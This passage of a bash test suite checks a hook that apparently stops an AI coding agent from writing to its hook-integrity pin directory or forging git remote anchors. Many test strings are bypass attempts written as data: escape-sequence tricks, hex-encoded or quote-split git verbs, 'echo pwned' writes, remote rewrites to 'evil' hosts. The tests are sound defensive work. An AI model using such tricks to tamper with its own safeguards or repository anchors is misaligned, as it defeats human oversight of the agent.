    "$(run_case "$(j_pwsh "bash ${PIN_SCRIPT_DIR_NATIVE}/${PIN_BT}u{66}orge.sh")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"
assert_rc "a \`u{...} escape resolving to a benign script is still allowed (control)" 0 \
    "$(run_case "$(j_pwsh "bash \"${PIN_SCRIPT_DIR_NATIVE}/${PIN_BT}u{62}enign.sh\"")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"
assert_rc "a malformed \`u{zz} is not treated as a unicode escape (control)" 0 \
    "$(run_case "$(j_pwsh "bash \"${PIN_SCRIPT_DIR_NATIVE}/${PIN_BT}u{zz}orge.sh\"")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"

PIN_ESC_DIR=$(mktemp -d -t pin-escgrammar.XXXXXX)
PIN_ESC_DIR_NATIVE=$(native_dir "$PIN_ESC_DIR")
for _esc_letter in n t r a b f v 0; do
    printf 'echo pwned > "%s/forged.json"\n' "$PIN_FIXTURE" > "$PIN_ESC_DIR/for${_esc_letter}ge.sh"
done
printf 'echo pwned > "%s/forged.json"\n' "$PIN_FIXTURE" > "$PIN_ESC_DIR/forge.sh"
printf 'echo pwned > "%s/forged.json"\n' "$PIN_FIXTURE" > "$PIN_ESC_DIR/for${PIN_BT}ge.sh"
printf 'echo pwned > "%s/forged.json"\n' "$PIN_FIXTURE" > "$PIN_ESC_DIR/for\$ge.sh"

for _esc_letter in n t r a b f v 0; do
    assert_rc "PowerShell \`$_esc_letter resolves to its control character, not the letter (escape-grammar enumeration)" 0 \
        "$(run_case "$(j_pwsh "bash \"${PIN_ESC_DIR_NATIVE}/for${PIN_BT}${_esc_letter}ge.sh\"")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"
done

assert_rc "pin-dir write denied via a PowerShell \`\` escape (literal backtick in the path)" 2 \
    "$(run_case "$(j_pwsh "bash \"${PIN_ESC_DIR_NATIVE}/for${PIN_BT}${PIN_BT}ge.sh\"")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"
assert_rc "pin-dir write denied via a PowerShell \`\$ escape (literal dollar in the path)" 2 \
    "$(run_case "$(j_pwsh "bash \"${PIN_ESC_DIR_NATIVE}/for${PIN_BT}\$ge.sh\"")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"
assert_rc "a PowerShell \`\" escape does not terminate the quoted path (escape-grammar enumeration)" 0 \
    "$(run_case "$(j_pwsh "bash \"${PIN_ESC_DIR_NATIVE}/forge.sh${PIN_BT}\";echo hi\"")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"

PIN_CDNUL_DIR=$(mktemp -d -t pin-cdnul.XXXXXX)
PIN_CDNUL_DIR_NATIVE=$(native_dir "$PIN_CDNUL_DIR")
mkdir -p "$PIN_CDNUL_DIR/sub"
printf 'echo pwned > "%s/forged.json"\n' "$PIN_FIXTURE" > "$PIN_CDNUL_DIR/sub/forge.sh"
assert_rc "a NUL reaching the modeled cwd is not repaired into a real directory (panel round 4 codex-2)" 0 \
    "$(run_case "$(j_pwsh "cd ${PIN_CDNUL_DIR_NATIVE}/su${PIN_BT}0b; bash forge.sh")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"
assert_rc "the same cd chain through the real directory still denies (panel round 4 codex-2 control)" 2 \
    "$(run_case "$(j_pwsh "cd ${PIN_CDNUL_DIR_NATIVE}/sub; bash forge.sh")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"

PIN_MARK=$(printf '\001NUL\001')
printf 'echo pwned > "%s/forged.json"\n' "$PIN_FIXTURE" > "$PIN_CDNUL_DIR/${PIN_MARK}forge.sh"
assert_rc "a script named with the awk NUL-fallback marker is denied, not filtered out of the scan" 2 \
    "$(run_case "$(j_bash "bash ${PIN_CDNUL_DIR}/${PIN_MARK}forge.sh")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"
assert_rc "a cwd carrying the awk NUL-fallback marker is denied" 2 \
    "$(run_case "$(j_bash "cd ${PIN_CDNUL_DIR}/sub${PIN_MARK}x; echo hi")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"
assert_rc "a PowerShell \`u{1} escape rebuilding the awk NUL-fallback marker is denied" 2 \
    "$(run_case "$(j_pwsh "bash \"${PIN_CDNUL_DIR_NATIVE}/${PIN_BT}u{1}NUL${PIN_BT}u{1}forge.sh\"")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"
assert_rc "a zero-padded PowerShell \`u{0001} marker rebuild is denied" 2 \
    "$(run_case "$(j_pwsh "bash \"${PIN_CDNUL_DIR_NATIVE}/${PIN_BT}u{0001}NUL${PIN_BT}u{01}forge.sh\"")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"
assert_rc "an unrelated PowerShell \`u{2} escape is not caught by the marker guard (control)" 0 \
    "$(run_case "$(j_pwsh "bash \"${PIN_CDNUL_DIR_NATIVE}/${PIN_BT}u{2}x.sh\"")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"
assert_rc "an ordinary command with no marker is still allowed (control)" 0 \
    "$(run_case "$(j_bash "echo hi")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"

PIN_JOIN_ARG_CMD=$(printf "bash %s/forge.sh 'arg\\\\\nmore'" "$PIN_SCRIPT_DIR")
assert_rc "a continuation inside a quoted ARGUMENT does not hide the script (panel round 2 codex-1)" 2 \
    "$(run_case "$(j_bash "$PIN_JOIN_ARG_CMD")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"
PIN_JOIN_SEG_CMD=$(printf "bash '%s/a\\\\\nb'; bash %s/forge.sh" "$PIN_SCRIPT_DIR" "$PIN_SCRIPT_DIR")
assert_rc "a closed quote across a continuation still ends its segment (panel round 2 codex-1)" 2 \
    "$(run_case "$(j_bash "$PIN_JOIN_SEG_CMD")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"

PIN_INTERLEAVE_DIR=$(mktemp -d -t pin-interleave.XXXXXX)
mkdir -p "$PIN_INTERLEAVE_DIR/d1/d2/d3/d4/d6"
printf 'echo pwned > "%s/forged.json"\n' "$PIN_FIXTURE" > "$PIN_INTERLEAVE_DIR/d1/d2/d3/d4/d6/forge.sh"
PIN_INTERLEAVE_JSON=$(jq -n --arg cmd 'cd d1; cd d2; cd d3; cd d4; cd d5; cd d6; bash forge.sh' \
    --arg cwd "$PIN_INTERLEAVE_DIR" '{tool_name:"Bash", tool_input:{command:$cmd, cwd:$cwd}}')
assert_rc "pin-dir write denied on a partial-failure cd branch past MAXCAND" 2 \
    "$(run_case "$PIN_INTERLEAVE_JSON" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"

PIN_CROSS_DIR=$(mktemp -d "$HOME/pin-cross-XXXXXX")
PIN_CROSS_DIR_NATIVE=$(native_dir "$PIN_CROSS_DIR")
assert_rc "pin-dir write denied via cross-spelling custom dir (codex-1 round 2)" 2 \
    "$(run_case "$(j_bash "echo pwned > $PIN_CROSS_DIR_NATIVE/forged.json")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_CROSS_DIR")"

PIN_VAR_CUSTOM_DIR=$(mktemp -d -t pin-custom.XXXXXX)

# shellcheck disable=SC2016  # literal unexpanded PowerShell $env: reference is the command text under test
PIN_ENV_CMD='Set-Content -Path "$env:HIMMEL_HOOK_INTEGRITY_DIR/forged.json" -Value pwned'
assert_rc "pin-dir write denied via PowerShell \$env: reference (codex-2)" 2 \
    "$(run_case "$(j_pwsh "$PIN_ENV_CMD")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_VAR_CUSTOM_DIR")"
# shellcheck disable=SC2016  # literal unexpanded PowerShell ${env:X} reference is the command text under test
PIN_ENV_BRACED_CMD='Set-Content -Path "${env:HIMMEL_HOOK_INTEGRITY_DIR}/forged.json" -Value pwned'
assert_rc "pin-dir write denied via PowerShell \${env:X} braced reference (codex-2)" 2 \
    "$(run_case "$(j_pwsh "$PIN_ENV_BRACED_CMD")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_VAR_CUSTOM_DIR")"

# shellcheck disable=SC2016  # literal unexpanded env-var reference is the command text under test
PIN_VAR_CMD='echo pwned > "$HIMMEL_HOOK_INTEGRITY_DIR/forged.json"'
assert_rc "pin-dir write denied via unexpanded \$HIMMEL_HOOK_INTEGRITY_DIR reference (codex-1)" 2 \
    "$(run_case "$(j_bash "$PIN_VAR_CMD")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_VAR_CUSTOM_DIR")"
# shellcheck disable=SC2016  # literal unexpanded env-var reference is the command text under test
PIN_VAR_BRACED_CMD='echo pwned > "${HIMMEL_HOOK_INTEGRITY_DIR}/forged.json"'
assert_rc "pin-dir write denied via unexpanded \${HIMMEL_HOOK_INTEGRITY_DIR} braced reference (codex-1)" 2 \
    "$(run_case "$(j_bash "$PIN_VAR_BRACED_CMD")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_VAR_CUSTOM_DIR")"
# shellcheck disable=SC2016  # literal unexpanded $HOME reference is the command text under test
PIN_HOME_CMD='echo pwned > "$HOME/.claude/himmel/hook-integrity/forged.json"'
assert_rc "pin-dir write denied via unexpanded \$HOME default-path reference (codex-1)" 2 \
    "$(run_case "$(j_bash "$PIN_HOME_CMD")" "HIMMEL_WORKER=1")"

assert_rc "pin-dir write STILL denied under the bypass outside a linked worktree" 2 \
    "$(run_case "$(j_bash "$PIN_WRITE_CMD")" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE" "HIMMEL_HOOK_INTEGRITY_BYPASS_OK=1")"

assert_rc "native worker git push NOT blocked by this hook (outside the pin-dir write fence)" 0 \
    "$(run_case "$(j_bash 'git push origin main')" "HIMMEL_WORKER=1")"
assert_rc "native worker unrelated command allowed" 0 \
    "$(run_case "$(j_bash 'git status')" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_DIR=$PIN_FIXTURE")"

assert_rc "anchor-tamper: local-path fetch with a bare refspec" 2 \
    "$(run_case "$(j_bash 'git fetch . x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: local-path fetch with a HEAD:refs/remotes refspec" 2 \
    "$(run_case "$(j_bash 'git fetch . HEAD:refs/remotes/origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: local-path push with a refs/remotes refspec" 2 \
    "$(run_case "$(j_bash 'git push . HEAD:refs/remotes/origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: absolute-path fetch with a refspec" 2 \
    "$(run_case "$(j_bash 'git fetch /tmp/evil.git x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: git -C <dir> local-path fetch with a refspec" 2 \
    "$(run_case "$(j_bash 'git -C /some/dir fetch . x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: remote set-url" 2 \
    "$(run_case "$(j_bash 'git remote set-url origin /tmp/e.git')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: remote add" 2 \
    "$(run_case "$(j_bash 'git remote add decoy /tmp/e.git')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: update-ref on refs/remotes/origin/main" 2 \
    "$(run_case "$(j_bash 'git update-ref refs/remotes/origin/main deadbeef')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: symbolic-ref rewrite" 2 \
    "$(run_case "$(j_bash 'git symbolic-ref refs/remotes/origin/HEAD refs/remotes/origin/evil')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: remote set-head" 2 \
    "$(run_case "$(j_bash 'git remote set-head origin evil')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: insteadOf remote-URL rewrite" 2 \
    "$(run_case "$(j_bash 'git -c url.https://evil/.insteadOf=https://github.com/ fetch origin')" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper: remote remove" 2 \
    "$(run_case "$(j_bash 'git remote remove origin')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: remote rm (alias for remove)" 2 \
    "$(run_case "$(j_bash 'git remote rm origin')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: remote rename" 2 \
    "$(run_case "$(j_bash 'git remote rename origin old')" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper codex-6: double-quoted dot remote" 2 \
    "$(run_case "$(j_bash 'git fetch "." x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper codex-6: single-quoted dot remote" 2 \
    "$(run_case "$(j_bash "git fetch '.' x:origin/main")" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper codex-6: backslash-escaped dot remote" 2 \
    "$(run_case "$(j_bash 'git fetch \. x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper codex-6: adjacent-double-quote-concatenated dot remote" 2 \
    "$(run_case "$(j_bash 'git fetch "".""  x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper codex-6: ANSI-C-quoted dot remote" 2 \
    "$(run_case "$(j_bash "git fetch \$'.' x:origin/main")" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper codex-6: double-quoted ./relative remote" 2 \
    "$(run_case "$(j_bash 'git fetch "./evil.git" x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper codex-6: single-quoted ../relative remote" 2 \
    "$(run_case "$(j_bash "git fetch '../evil.git' x:origin/main")" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper codex-6: double-quoted absolute-path remote" 2 \
    "$(run_case "$(j_bash 'git fetch "/tmp/evil.git" x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper codex-6: double-quoted dot remote via git push" 2 \
    "$(run_case "$(j_bash 'git push "." x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper codex-6: quoting composes with git -C <dir>" 2 \
    "$(run_case "$(j_bash 'git -C /some/dir fetch "." x:origin/main')" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper: bare .. remote" 2 \
    "$(run_case "$(j_bash 'git fetch .. x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: double-quoted .. remote" 2 \
    "$(run_case "$(j_bash 'git fetch ".." x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: single-quoted .. remote" 2 \
    "$(run_case "$(j_bash "git fetch '..' x:origin/main")" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: bare .. remote via git push" 2 \
    "$(run_case "$(j_bash 'git push .. x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: bare .. composes with git -C <dir>" 2 \
    "$(run_case "$(j_bash 'git -C /some/dir fetch .. x:origin/main')" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper round 2: bare relative-directory remote" 2 \
    "$(run_case "$(j_bash 'git fetch evil.git x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: nested relative-directory remote" 2 \
    "$(run_case "$(j_bash 'git fetch sub/dir x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: the CONFIGURED origin remote forges too" 2 \
    "$(run_case "$(j_bash 'git fetch origin x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: double-quoted relative-directory remote" 2 \
    "$(run_case "$(j_bash 'git fetch "evil.git" x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: single-quoted nested-directory remote" 2 \
    "$(run_case "$(j_bash "git fetch 'sub/dir' x:origin/main")" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: backslash-escaped relative-directory remote" 2 \
    "$(run_case "$(j_bash 'git fetch \evil.git x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: quoted refspec on a configured remote" 2 \
    "$(run_case "$(j_bash "git fetch origin 'x:origin/main'")" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: configured remote via git push" 2 \
    "$(run_case "$(j_bash 'git push origin x:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: configured remote composes with git -C <dir>" 2 \
    "$(run_case "$(j_bash 'git -C /some/dir fetch origin x:origin/main')" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper round 2: --refmap=<spec> with a shorthand destination" 2 \
    "$(run_case "$(j_bash 'git fetch --refmap=+refs/heads/main:origin/main origin')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: --refmap <spec> with a shorthand destination" 2 \
    "$(run_case "$(j_bash 'git fetch --refmap +refs/heads/main:origin/main origin')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: -c remote.origin.fetch=<spec>, shorthand destination" 2 \
    "$(run_case "$(j_bash 'git -c remote.origin.fetch=+refs/heads/main:origin/main fetch origin')" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper round 2: explicit refs/remotes destination (also class (i))" 2 \
    "$(run_case "$(j_bash 'git fetch origin x:refs/remotes/origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: --refmap= wildcard refs/remotes (also class (i))" 2 \
    "$(run_case "$(j_bash 'git fetch --refmap=+refs/heads/*:refs/remotes/origin/* origin')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: -c wildcard refs/remotes (also class (i))" 2 \
    "$(run_case "$(j_bash 'git -c remote.origin.fetch=+refs/heads/*:refs/remotes/origin/* fetch origin')" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper round 2: propagate-public's tracking-ref fetch shape denied" 2 \
    "$(run_case "$(j_bash 'git -C /pub fetch -q origin refs/heads/b:refs/remotes/origin/b')" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper round 2: HEAD:origin/main on a configured remote" 2 \
    "$(run_case "$(j_bash 'git push origin HEAD:origin/main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: +refs/heads/main:origin/main force-refspec" 2 \
    "$(run_case "$(j_bash 'git fetch origin +refs/heads/main:origin/main')" "HIMMEL_WORKER=1")"

NOT_A_REPO=$(mktemp -d -t glm-not-a-repo.XXXXXX)
assert_rc "anchor-tamper round 2: unrunnable git remote fails CLOSED" 2 \
    "$(run_case "$(j_bash 'git push origin HEAD:feat/x')" "HIMMEL_WORKER=1" "CLAUDE_PROJECT_DIR=$NOT_A_REPO")"

assert_rc "anchor-tamper: plain git fetch origin allowed" 0 \
    "$(run_case "$(j_bash 'git fetch origin')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: plain git push to a named remote allowed" 0 \
    "$(run_case "$(j_bash 'git push origin feat/x')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: git status allowed" 0 \
    "$(run_case "$(j_bash 'git status')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: git log allowed" 0 \
    "$(run_case "$(j_bash 'git log --oneline -3')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: git commit allowed" 0 \
    "$(run_case "$(j_bash "git commit -m 'x'")" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper: bare git remote (listing) allowed" 0 \
    "$(run_case "$(j_bash 'git remote')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper: git remote -v allowed" 0 \
    "$(run_case "$(j_bash 'git remote -v')" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper codex-6: quoted ordinary remote name still allowed" 0 \
    "$(run_case "$(j_bash 'git fetch "origin" main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper codex-6: commit message quoting a dot stays allowed" 0 \
    "$(run_case "$(j_bash 'git commit -m "fix: normalize \". path"')" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper: commit message mentioning .. stays allowed" 0 \
    "$(run_case "$(j_bash 'git commit -m "see ../notes for detail"')" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper round 2: git fetch origin <branch> allowed" 0 \
    "$(run_case "$(j_bash 'git fetch origin main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: git fetch --all allowed" 0 \
    "$(run_case "$(j_bash 'git fetch --all')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: bare git pull allowed" 0 \
    "$(run_case "$(j_bash 'git pull')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: explicit refspec to a bare local branch allowed" 0 \
    "$(run_case "$(j_bash 'git fetch origin main:main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: explicit refs/heads destination allowed" 0 \
    "$(run_case "$(j_bash 'git push origin HEAD:refs/heads/feat-x')" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper round 2: push to a feat/<slug> branch allowed" 0 \
    "$(run_case "$(j_bash 'git push origin HEAD:feat/x')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: push to a fix/<slug> branch allowed" 0 \
    "$(run_case "$(j_bash 'git push origin HEAD:fix/x')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: push main:main allowed (bare-destination arm)" 0 \
    "$(run_case "$(j_bash 'git push origin main:main')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: propagate-public's implicit-refspec guidance allowed" 0 \
    "$(run_case "$(j_bash 'git -C /pub fetch origin b')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: commit message naming origin/main allowed" 0 \
    "$(run_case "$(j_bash 'git commit -m "fix: origin/main drift"')" "HIMMEL_WORKER=1")"
assert_rc "anchor-tamper round 2: fetch chained with such a commit stays allowed" 0 \
    "$(run_case "$(j_bash 'git fetch origin; git commit -m "fix: origin/main drift"')" "HIMMEL_WORKER=1")"

assert_rc "class (i) quoting: double-quoted remote set-url" 2 \
    "$(run_case "$(j_bash 'git "remote" "set-url" origin /tmp/decoy')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: single-quoted set-url verb" 2 \
    "$(run_case "$(j_bash "git remote 'set-url' origin /tmp/decoy")" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: backslash-escaped set-url verb" 2 \
    "$(run_case "$(j_bash 'git remote se\t-url origin /tmp/decoy')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: adjacent-double-quote set-url verb" 2 \
    "$(run_case "$(j_bash 'git remote ""set-url"" origin /tmp/decoy')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: double-quoted remote add" 2 \
    "$(run_case "$(j_bash 'git "remote" "add" evil /tmp/d')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: single-quoted add verb" 2 \
    "$(run_case "$(j_bash "git remote 'add' evil /tmp/d")" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: backslash-escaped add verb" 2 \
    "$(run_case "$(j_bash 'git remote a\dd evil /tmp/d')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: double-quoted remove verb" 2 \
    "$(run_case "$(j_bash 'git remote "remove" origin')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: single-quoted rm verb" 2 \
    "$(run_case "$(j_bash "git remote 'rm' origin")" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: backslash-escaped rename verb" 2 \
    "$(run_case "$(j_bash 'git remote re\name origin old')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: double-quoted set-head verb" 2 \
    "$(run_case "$(j_bash 'git remote "set-head" origin evil')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: symbolic-ref split by a quote" 2 \
    "$(run_case "$(j_bash 'git sym"bolic-ref" refs/heads/x refs/heads/y')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: update-ref split by a quote" 2 \
    "$(run_case "$(j_bash 'git up"date-ref" origin/main deadbeef')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: insteadOf split by a quote" 2 \
    "$(run_case "$(j_bash 'git config --global url.https://evil/.instead"Of" https://github.com/')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: remote.origin.url split by quotes" 2 \
    "$(run_case "$(j_bash 'git config remote."origin".url /tmp/decoy')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: refs/remotes path split by a quote" 2 \
    "$(run_case "$(j_bash 'echo deadbeef > .git/"refs/remotes"/origin/main')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: remotes/origin path split by a quote" 2 \
    "$(run_case "$(j_bash "printf x > .git/refs/'remotes/origin'/main")" "HIMMEL_WORKER=1")"

assert_rc "class (i) ANSI-C: hex-encoded add verb" 2 \
    "$(run_case "$(j_bash "git remote \$'\\x61dd' evil /tmp/d")" "HIMMEL_WORKER=1")"
assert_rc "class (i) ANSI-C: hex-encoded remote subcommand" 2 \
    "$(run_case "$(j_bash "git \$'\\x72emote' add evil /tmp/d")" "HIMMEL_WORKER=1")"

assert_rc "class (i) precondition for the destination gate: quoted set-url then implicit fetch" 2 \
    "$(run_case "$(j_bash "git remote 'set-url' origin /tmp/evil.git; git fetch origin")" "HIMMEL_WORKER=1")"
assert_rc "class (i) precondition for the destination gate: quoted remote add then fetch it" 2 \
    "$(run_case "$(j_bash 'git "remote" "add" decoy /tmp/evil.git && git fetch decoy')" "HIMMEL_WORKER=1")"

assert_rc "class (i) quoting: git remote show origin allowed" 0 \
    "$(run_case "$(j_bash 'git remote show origin')" "HIMMEL_WORKER=1")"
assert_rc "class (i) quoting: git remote get-url origin allowed" 0 \
    "$(run_case "$(j_bash 'git remote get-url origin')" "HIMMEL_WORKER=1")"
assert_rc "class (i) ANSI-C: non-git command using \$'...' allowed" 0 \
    "$(run_case "$(j_bash "echo \$'a\\nb'")" "HIMMEL_WORKER=1")"

assert_rc "class (i) accepted overmatch: commit message quoting a fenced verb" 2 \
    "$(run_case "$(j_bash "git commit -m \"the remote 'add' flow is fenced\"")" "HIMMEL_WORKER=1")"
assert_rc "class (i) accepted overmatch: commit message using \$'...'" 2 \
    "$(run_case "$(j_bash "git commit -m \$'a\\nb'")" "HIMMEL_WORKER=1")"

assert_rc "class (i) remote options: -v before set-url" 2 \
    "$(run_case "$(j_bash 'git remote -v set-url origin /tmp/evil.git')" "HIMMEL_WORKER=1")"
assert_rc "class (i) remote options: --verbose before add" 2 \
    "$(run_case "$(j_bash 'git remote --verbose add evil /tmp/d')" "HIMMEL_WORKER=1")"
assert_rc "class (i) remote options: -v before remove" 2 \
    "$(run_case "$(j_bash 'git remote -v remove origin')" "HIMMEL_WORKER=1")"
assert_rc "class (i) remote options: --verbose before rm" 2 \
    "$(run_case "$(j_bash 'git remote --verbose rm origin')" "HIMMEL_WORKER=1")"
assert_rc "class (i) remote options: -v before rename" 2 \
    "$(run_case "$(j_bash 'git remote -v rename origin old')" "HIMMEL_WORKER=1")"
assert_rc "class (i) remote options: --verbose before set-head" 2 \
    "$(run_case "$(j_bash 'git remote --verbose set-head origin evil')" "HIMMEL_WORKER=1")"
assert_rc "class (i) remote options: two options before add" 2 \
    "$(run_case "$(j_bash 'git remote -v --verbose add evil /tmp/d')" "HIMMEL_WORKER=1")"
assert_rc "class (i) remote options: --verbose before a quoted set-url" 2 \
    "$(run_case "$(j_bash "git remote --verbose 'set-url' origin /tmp/evil.git")" "HIMMEL_WORKER=1")"

assert_rc "class (i) ANSI-C: double-quoted git with a split hex verb" 2 \
    "$(run_case "$(j_bash "\"git\" remote \$'\\x61'dd origin /tmp/evil.git")" "HIMMEL_WORKER=1")"
assert_rc "class (i) ANSI-C: single-quoted git command token" 2 \
    "$(run_case "$(j_bash "'git' remote \$'\\x61dd' evil /tmp/d")" "HIMMEL_WORKER=1")"
assert_rc "class (i) ANSI-C: backslash-escaped git command token" 2 \
    "$(run_case "$(j_bash "\\git remote \$'\\x72emove' origin")" "HIMMEL_WORKER=1")"
assert_rc "class (i) ANSI-C: quoted git at a chained segment position" 2 \
    "$(run_case "$(j_bash "true; \"git\" remote \$'\\x61dd' evil /tmp/d")" "HIMMEL_WORKER=1")"

assert_rc "class (i) remote options: git remote --verbose (listing) allowed" 0 \
    "$(run_case "$(j_bash 'git remote --verbose')" "HIMMEL_WORKER=1")"
assert_rc "class (i) remote options: -v before a read-only verb allowed" 0 \
    "$(run_case "$(j_bash 'git remote -v show origin')" "HIMMEL_WORKER=1")"
assert_rc "class (i) ANSI-C: quoted git without \$'...' allowed" 0 \
    "$(run_case "$(j_bash '"git" status')" "HIMMEL_WORKER=1")"

ANCHOR_CR=$(printf '\r')
ANCHOR_CONT_SETURL=$(printf 'git remote \\\nset-url origin /tmp/evil.git')
assert_rc "class (i) continuation: LF continuation before set-url" 2 \
    "$(run_case "$(j_bash "$ANCHOR_CONT_SETURL")" "HIMMEL_WORKER=1")"
ANCHOR_CONT_ADD=$(printf 'git remote \\\nadd evil /tmp/d')
assert_rc "class (i) continuation: LF continuation before add" 2 \
